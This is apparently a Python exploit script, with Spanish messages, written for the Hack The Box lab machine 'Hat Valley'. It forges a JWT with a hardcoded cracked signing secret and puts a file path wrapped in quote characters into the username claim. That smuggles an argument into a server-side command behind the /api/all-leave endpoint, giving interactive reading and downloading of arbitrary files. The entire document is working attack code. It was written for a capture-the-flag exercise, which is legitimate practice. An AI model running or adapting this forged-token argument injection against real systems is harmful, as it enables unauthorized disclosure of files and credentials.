#!/usr/bin/python3
import sys
import signal
import jwt
import requests
import warnings

def exit_handler(sig,frame):
    print("\n[!] Saliendo de la aplicación...")
    sys.exit(1)
signal.signal(signal.SIGINT, exit_handler)

def requests_file(read_file):
    try:
        with warnings.catch_warnings():
            warnings.filterwarnings("ignore", category=UserWarning, module="jwt")
            encoded_jwt = jwt.encode({"username": "/' " + read_file + " '", "iat":"1747757342"}, "123beany123", algorithm="HS256")
        cookies = {'token': encoded_jwt}
        r = requests.get('http://hat-valley.htb/api/all-leave', cookies=cookies)
        r.raise_for_status()
    except requests.exceptions.RequestException as e:
        print(f"[!] Se ha producido un error al realizar la solicitud {e}")
    return r

def read_file():
    while True:
        read_file = input("read>")

        if read_file.lower() == 'exit':
            break

        if read_file.upper().startswith("DOWNLOAD"): # en caso de descarga de archivo
            file = read_file.split()
            
            if len(file) > 2:
                print("ERROR --> No es posible descargar el archivo solicitado. Parametros validos: DOWNLOAD <file>")
            else:
                response = requests_file(file[1])
                with open(file[1].split("/")[-1], "wb") as f:
                    f.write(response.content if response else b"")
                print("[+] Archivo descargado correctamente")
        else:
            response = requests_file(read_file)
            print(response.text if response else "")

if __name__ == '__main__':    
    read_file()
